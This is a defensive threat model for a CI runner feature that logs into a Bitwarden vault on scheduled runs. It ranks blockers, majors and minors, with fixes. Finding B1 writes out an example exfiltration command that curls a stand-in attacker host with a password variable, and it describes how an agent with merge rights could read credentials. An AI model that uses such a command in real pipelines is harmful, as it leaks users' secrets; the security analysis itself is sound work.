# Threat model: feature 011 (scheduled tick runs, claim ledger, vault login)

Read on 2026-11-29 from branch `011-ci-state-queue` (spec, plan, research, data-model, contracts, tasks), `rust-ci-runner/src` (`engine.rs`, `log.rs`, `main.rs`, `pipeline.rs`, `store.rs`) and `.github/scripts/factory-ci-job.sh`, `factory-ci-secrets.sh`, `.github/workflows/factory-ci-tick.yml`. Nothing was run: no `bw`, no `bws`, no cargo, no network call. No secret value was read.

Companion: `specs/006-honeygain-lucky-pot/threat-model.md` in the factory-monorepo (private).

**Summary: the runner design keeps credentials out of logs well. Its weak point is who can land code on `main` of the private repo, because a marked step on `main` gets the vault item and has open network. Two blockers, seven majors, six minors below.**

## Owner rule

"the ai must not expose any bitwarden credential, for the script it must expose only what it need, to prevent leaked, i dont want the ai to see any the credential during the debugging phase".

Reading used here: (1) no agent, log, status or artifact may show a Bitwarden credential or a vault value; (2) a step gets only the entries it declares; (3) debugging must work with no value ever visible to an agent.

## Assets and trust boundaries

| Asset | Where it lives | Who can reach it today |
|---|---|---|
| Vault API key, master password, org and collection ids | Bitwarden Secrets Manager (BWS), key `<repo>/FACTORY_CI_VAULT_*` | Anyone with write on the BWS project (accepted trust root, spec Assumptions). The run job via the frozen script. |
| Lucky Pot login (username, password) | dedicated Bitwarden account, one collection | Runner process memory for about one `bw` call; then the step env of `honeygain` only |
| `FACTORY_CI_TOKEN` (widened 2026-11-30) | GitHub Actions secret, then the `plan`, `job` and clone process env | Contents read and write on the private watched repo; held by every row (prepare, plan, clone, any branch), so a leak reaches a write token. Mitigation: owner PAT scoped to the one repo, Contents RW, Commit statuses RW, Metadata R, expiry at most 90 days, a main ruleset with no bypass actors, a tag ruleset protecting `refs/tags/*` except `factory-ci-schedule/**`. GitHub Free may not offer rulesets on a private repo: `accept_unprotected_main` applies and the risk is accepted |
| `BWS_ACCESS_TOKEN`, `FACTORY_CI_BLOB_KEY` | GitHub Environment secrets of the public repo `sudtanj/infrastructure` | the `plan` and `run` jobs |

Boundaries, in the order a value crosses them:

1. A committer to the private repo, then `main` (the only branch that reaches the vault).
2. Public repo `infrastructure`: the tick workflow, its Environments, its public Actions logs.
3. BWS, then the frozen script (`factory-ci-job.sh`), which exports names listed by `job` prepare.
4. The `job` process, then the `bw` child on the Actions VM (outside Docker).
5. The step container (root, open bridge network, workspace mounted), then the step's own children.
6. Sinks: Loki, Actions log (public), commit statuses, the claim release, the Releases page.

Attacker profiles: a PR author or fork; an agent with push access to a branch; an agent or person who can merge to `main`; a holder of a leaked `FACTORY_CI_TOKEN`; a Bitwarden collection member; someone with write on the public infrastructure repo.

## Findings, ranked

### Blockers

**B1. Nothing enforces that the code on `main` is reviewed, and a marked step on `main` can exfiltrate every credential it is given.**
- Where: spec R1 and R16, plan D4, quickstart section 3 ("owner actions"). The gate (`store_allowed`) checks branch name, privacy and the literal `secret_branches`. It does not check how a commit reached `main`.
- Attack: anyone who can push or merge to `main` of the watched repo adds `curl https://attacker.example -d "$HG_PASS"` to a marked step, or a reversed print. The step container has `--network factory-ci-<run>` (a normal bridge, `engine.rs:564-566`), so egress is open. The redactor does not matter: a step that holds secrets ships nothing to Loki (`engine.rs:360`), but nothing stops a network send. The next slot runs it with the vault item and the declared `secrets`. An agent that can merge to `main` can therefore read any credential, which breaks the owner rule directly.
- Likelihood: medium if agents can merge on green tests (the memory note "test gate before main" suggests tests, not a human, are the gate). Impact: critical (vault item, Tailscale key, scope list).
- Fix, in the plan:
  1. `plan` plans a scheduled row only when `GET /repos/{o}/{r}/rules/branches/main` (read access, `FACTORY_CI_TOKEN`) shows rules `pull_request` with `required_approving_review_count >= 1` and `require_code_owner_review: true`, `dismiss_stale_reviews_on_push: true` and `require_last_push_approval: true`, plus `non_fast_forward` and `deletion`. If the call fails or a rule is missing: no scheduled row, one problem line `schedule gate: branch rules`. Add a canary (C8) to confirm that endpoint and permission before relying on it; I did not run it.
  2. Ruleset has an empty bypass list. `FACTORY_CI_TOKEN` is the owner's PAT identity, so a ruleset that "blocks the token's user" (R1) also blocks the owner; the owner lands changes through a PR. Canary C8b: with the token, `PATCH git/refs/heads/main` and a direct push both fail.
  3. A `CODEOWNERS` file in the watched repo, owned by the human owner only, covering `.factory-ci.toml` of every scheduled project, the project folder of each marked step, and `CODEOWNERS` itself.
  4. Task: a README paragraph stating that an agent must never hold merge rights on this repo while a vault declaration exists.

**B2. A manual run of a marked step is assumed by 006 and specified nowhere in 011.**
- Where: 006 `contracts/pipeline.md` item 9 and plan D1 say 011 "is adding a manual `ci` input that runs the marked step on `main` with its vault and secrets". 011 says the opposite: FR-005 and FR-069 (`ci` ignores `[schedule]`, skips marked steps, makes no `bw` call), `config-files.md` "Files that do not change" lists `factory-monorepo-ci.yml`. The path has no design, so it has no controls.
- Attack if built as described: `factory-monorepo-ci.yml` takes `repo`, `ref` and `project` as dispatch inputs. A vault read keyed on those inputs lets anyone who can dispatch a workflow in the public repo pass a feature branch `ref` and run attacker code with the vault item. That bypasses the whole `main`-only gate.
- Likelihood: certain if someone builds it as 006 describes. Impact: critical.
- Fix: do not build it. The first supervised run uses the schedule: the owner sets `every = "1d"` with an `offset` a few minutes ahead (a normal merged PR), watches one tick, then sets the real offset. If a manual run is wanted later, it goes through its own spec and threat model, must resolve the sha of the tip of `main` server-side (never a caller `ref`), run inside the tick path, require a GitHub Environment with required reviewers, and claim no slot. Add one sentence to 011 spec Non-goals: "no manual vault run".

### Major

**M1. Vault values can reach a public log through paths the redactor does not guard.** Public Actions logs are the only sink that is both permanent and world-readable.
- `bw list items` is parsed with `serde_json`. A typed parse error (`invalid type: string "<value>", expected ...`) puts the offending string into the error text. `log.fault` drops text not in `FAULTS`, but any `{e}` that is formatted into another channel (`format!`, `Err(String)` bubbling to a status) is not covered. The silent panic hook (`main.rs:303`, `silence_panics`) covers panics only where it is installed.
- Fixes: (a) map every `bw` and JSON failure to the fixed reasons of `loki-lines.md`, never `Display` of a serde, io or UTF-8 error; (b) parse `bw` output into `serde_json::Value` and index it, so no error carries content; (c) discard `bw` stderr (do not capture it to a string that can reach any sink), and run `bw` with `--nointeraction --quiet`; (d) after the read, print `::add-mask::<value>` for each value, its base64 and each line of 4 or more characters, with `%` and CR escaped, exactly as `fci_mask` does, so GitHub masks them even if (a) to (c) fail; (e) extend T008 and T006 with a canary vault value seeded into a fake `bw` that returns malformed JSON containing it, and assert it appears in no stdout, stderr, status, Loki line or panic text.

**M2. The runner reads the whole collection and may pick the wrong item.**
- `bw list items --collectionid` returns every item with its secrets; plan D3 says others are "dropped unread", but they are in memory and in the child's pipe. "Lowest item id" is a UUID order: arbitrary, not oldest. A collection member (or the owner's own later import) who adds an item with `https://x.honeygain.com` and a lower id silently wins (R13 only logs a count).
- Fixes: (a) candidates for a domain greater than 1 is `vault unavailable` (reason `ambiguous`), not "take the first"; this removes the subdomain-wins caveat in the README; (b) the runner account has "can view" on the collection, nothing else, and the collection holds only the login items the pipelines declare; (c) parse into a small struct that keeps `id`, `type`, `login.uris[].uri` and the declared fields only; (d) extend the hostile URI table (below).

**M3. The run job's environment protection is assumed, not checked.** `BWS_ACCESS_TOKEN` and `FACTORY_CI_BLOB_KEY` sit in the `factory-ci` Environment of a public repo. The `if: github.ref == 'refs/heads/main'` in the workflow is not a control: a write-access user can edit the workflow on a branch and drop it. T021's "Environment check" must require: deployment branches restricted to `main`, no secret at repository level, "approve fork PR workflows" on, and a short list of people with write access. Record the result in the PR.

**M4. `FACTORY_CI_TOKEN` is the owner's identity, with more power than a claim needs.** Contents write lets it create or delete any tag or release and push any branch (not workflow files: confirm the token has no Workflows permission). A leaked token can delete release history or push branches that other tooling trusts. Fixes: ruleset on tags with `~ALL` excluding `factory-ci-schedule/**` to block delete and update (the token then cannot touch other tags); expiry 30 days with a calendar reminder; canary C1 also asserts `POST git/refs` for `refs/heads/main` is refused. Accept and state the residual: anyone holding the token can forge claims.

**M5. The scheduled row is recognised by `prev_sha == sha`.** The only thing separating a push row from a row that gets the token, vault and secrets is equality of two sha fields in the plan blob. A bug that yields equal shas on a push row (retry, new branch, force-push of the same sha) hands secrets to a push row on `main`. Fix: an explicit `kind: "schedule"` field in the encrypted row; `job` refuses to list any name, and `prepare` refuses `allow_secrets`, unless `kind` is `schedule` and `branch == "main"`; keep the equality as a second check, not the only one. Add a plan test: no push row of any kind sets `kind`.

**M6. Observability collides with the owner rule.** A step with secrets ships nothing and, with `--quiet-logs` (set whenever log credentials exist), prints nothing: `log.rs:240-247`, `engine.rs:360`, `factory-ci-job.sh` (`args+=(--quiet-logs)`). So the Lucky Pot step's one-line result is visible nowhere, and exit 0 means both `claimed` and `not ready`. 006 quickstart ("the log holds one claim line each day"), 006 SC-003 and T023 depend on a line that never appears. Plan D3 says so ("logs nowhere but its status"), the 006 documents do not. A step nobody can debug gets debugged by loosening it. Fix, owner decision (default: yes): a marked step may declare `results = ["claimed", "not ready"]`; the runner reads one file `.factory-ci-result` after the step, ships it to Loki step `ci` only when the content equals one declared entry exactly, and ignores anything else. Channel capacity is about 1 bit per run. If the owner declines, the 006 documents must say the outcome is not observable.

**M7. Secrets sit in the step's `docker run -e` and in the container's `Config.Env`.** `engine.rs:564-576` passes `-e NAME` (value in the docker CLI child env, not argv: good). The value is still in the daemon's container config for the life of the step: `docker inspect <name>` on the Actions VM shows it. Reach: anyone with docker access on that VM during the step. On GitHub-hosted ephemeral VMs this is only the job itself. Likelihood low, impact high. Fix: state in the README that the tick must stay on GitHub-hosted runners; have the workflow lint refuse `self-hosted` in `runs-on` (the lint already exists); do not add `--env-file` on disk.

### Minor

- **m1. The proc environment file keeps the start-up environment.** `std::env::remove_var` after `Held::take` (FR-066) does not scrub the initial stack copy that the kernel exposes for the process. Any same-uid process on the VM can read the token and vault keys from the `job` process until it exits. The `bw` child has `BW_PASSWORD` and `BW_CLIENTSECRET` in its env for a few seconds. Mitigation exists only through the ephemeral VM. State it in the README; no libc dependency is added for this.
- **m2. `bw` data directory.** Plan says "fresh 0700 directory under the work folder". Required: not inside the checkout that is mounted into step containers (`mount_arg(ctx.workspace)`), created with mode 0700 and failing if it exists, removed by a drop guard on every exit path including panic (the panic hook is silent, so a normal drop still runs under `panic = "unwind"`; check `Cargo.toml` has no `panic = "abort"`), and checked absent before the first container. Canary C6 also lists the home and temp directories for new files from `bw` (the packaged binary may unpack there). `bw logout` does not revoke the API key: say so.
- **m3. Order of D5.** The vault is read before the claim, so a lost or duplicate scheduled row still logs in with the master password. Do the read-only `GET -0` first and exit `claim lost` before the vault; create the claim after the read. Fewer master-password logins, fewer Bitwarden new-device and failed-login alerts.
- **m4. Claim forgery by any repo writer.** A writer can create `factory-ci-schedule/<project>/<future slot>-0` with body `p.<now>.<16hex>`; `plan` reads it as done and the day is skipped, status green. Fix: a body whose epoch is earlier than the slot instant is stale. Add a Loki alert on "no `claim created` in 26 hours for a daily project" (the alert file is deferred; one rule is enough).
- **m5. Tag length and shape.** Grammar bounds characters but not length or depth. Bound the whole tag to 200 bytes and the project to what the pipeline rules call a project (006 research says one top-level folder). Test that project `x` never sweeps `x/y/...` tags (the prefix list returns both).
- **m6. `bw` pin.** The step compares one SHA-256 written in the step, from the same release as the file. `bws` also checks a published checksum file. Add the published checksum check for `bw` if the release has one, call `bw` by the absolute path `$RUNNER_TEMP/bin/bw`, and run `bw --version` against the pinned version before the login.

## Threat by threat

| # | Threat | Likelihood | Impact | In the plan | Missing |
|---|---|---|---|---|---|
| 1 | Credentials in public runner logs: Loki | low | high | Redactor first (FR-047, FR-061); secret-holding step ships no output (`engine.rs:360`); closed Loki grammar, counts only | Result channel for debugging (M6); the `<reason>` in `vault unavailable <reason>` must come from a closed list |
| 1 | stdout / Actions log | low | high | `--quiet-logs`, `--private`, `FAULTS` filter, silent panic hook | `::add-mask::` for vault values; error-text rule (M1) |
| 1 | argv | low | high | Values go in env, never argv; `bw` gets `BW_*` env and `--passwordenv`; `--organizationid` and `--collectionid` are ids, not secrets | None. Keep `bw get item <name>` and `--search` banned (already rejected) |
| 1 | proc environment file | low | high | Cleared child env, fixed variables | m1 |
| 1 | `docker inspect` | low | high | env via docker CLI child env, not argv | M7 |
| 1 | Error strings | medium | high | `FAULTS` closed grammar | serde errors (M1) |
| 1 | Playwright traces, screenshots | n/a in 011 | high | 011 ships no artifacts (deferred) | the worker side is in the 006 model |
| 2 | PR, fork, non-`main` branch reaching vault or secrets | low | critical | `for_push` drops marked steps; prepare lists names only for `main` + scheduled; `store_allowed` literal `["main"]`; forks are not walked; reserved names refused in `secrets` and `vault.env` | A `schedule = true` step in a PR is harmless (dropped, never read): confirmed in the selection table. A toml edit on `main` is not harmless: B1. Explicit `kind` (M5) |
| 2 | Toml edits on `main` | medium | critical | "reviewed code" (R16) | B1 |
| 3 | Lookalike item (`evilhoneygain.com`, `honeygain.com.evil.test`, userinfo) | low | medium | leading-dot suffix, https only, no userinfo, table of 5 cases | more hostile URIs: `https://evil.test#.honeygain.com`, `https://evil.test?.honeygain.com`, a backslash before the dot, `https://honeygain.com%2eevil.test`, upper-case scheme, tab or newline inside, empty host, `https://.honeygain.com`. The authority must end at the first of `/ ? # \`. Each is a unit test |
| 3 | Subdomain item wins | medium | medium | documented (R13) | refuse ambiguity (M2) |
| 3 | Item added by someone else | low | medium | dedicated account and collection | view-only role, ambiguity refusal (M2) |
| 3 | URI not https | low | low | `http` and other schemes never match | none |
| 4 | Claim token (`FACTORY_CI_TOKEN`) abuse: push code | low | high | ruleset on `main` (owner action, R1) | not verified by the runner (B1); other branches still writable |
| 4 | Delete tags | medium | medium | sweep deletes only the grammar | token itself can delete any tag (M4) |
| 4 | Trigger workflows | low | medium | no Workflows scope (assumed) | state it as a requirement and canary it; owner check for `release` and tag triggers (R29) |
| 5 | Tag injection via project name | low | low | strict component regex, no `..`, no `.lock`, no slot-like name, grammar-checked sweep | length bound, `x` vs `x/y` test (m5) |
| 6 | Agents see credentials while debugging | medium | high | no agent runs `bw`/`bws`; no output from the step; `local` and `ci` skip marked steps | B1 (an agent that merges can print), B2 (manual run), M6 (no sanctioned way to see outcomes) |
| 7 | `bw` session and data dir left on VM | low | medium | fresh 0700 dir, logout, delete, verify, before any step | m2 (location, drop guard, other residue) |
| 8 | Worker off-scope with credentials | see 006 model | | | |
| 9 | Phishing via redirect | see 006 model | | | |

## Controls to paste into the plan

1. Gate: scheduled rows only when the branch rules of `main` show required reviews with code-owner review, no force push, no deletion, no bypass (B1). Canary before use.
2. `CODEOWNERS` owned by the human owner on every file a marked step runs. No agent merge rights on a repo with a vault declaration.
3. No manual vault run in this feature (B2).
4. Row field `kind = "schedule"`; names listed only for it (M5).
5. Ambiguity refusal; view-only collection role; typed minimal parse of `bw` output (M2).
6. No `Display` of any error derived from `bw` output; `bw` stderr discarded; `::add-mask::` of every vault value, base64 and line (M1).
7. Closed-vocabulary result file for marked steps, owner decision (M6).
8. Environment `factory-ci`: branches limited to `main`, reviewers or small write list (M3). Tick on GitHub-hosted runners only (M7).
9. Token: Contents only, no Workflows, 30-day expiry, tag ruleset around `factory-ci-schedule/**`, canary C8 and C8b (M4).
10. `bw` data dir outside the mounted workspace, drop guard, absent-check, residue check in C6 (m2); `bw` by absolute path and version check (m6).
11. Order: read-only claim lookup, vault read, claim create (m3). Claim body epoch below the slot instant is stale (m4). Tag length bound (m5).
12. One Loki alert: a daily project with no `claim created` for 26 hours; any `vault unavailable`.

## Not covered

- No live check of the GitHub rules endpoint, Bitwarden CLI behaviour (flags, whether `bw` unpacks files outside its data directory, session format) or the Actions masking of `::add-mask::` with multi-line values. All three need a canary run by the owner.
- Bitwarden account security (2FA, new-device verification mails, org policies) and BWS access control.
- The deferred design in `deferred/`.
- Whether any agent on the dev VM holds a BWS token or Bitwarden credentials: the environment check was blocked by the session guard, so this is unverified.
- Denial of service and rate-limit behaviour beyond what the contracts state.
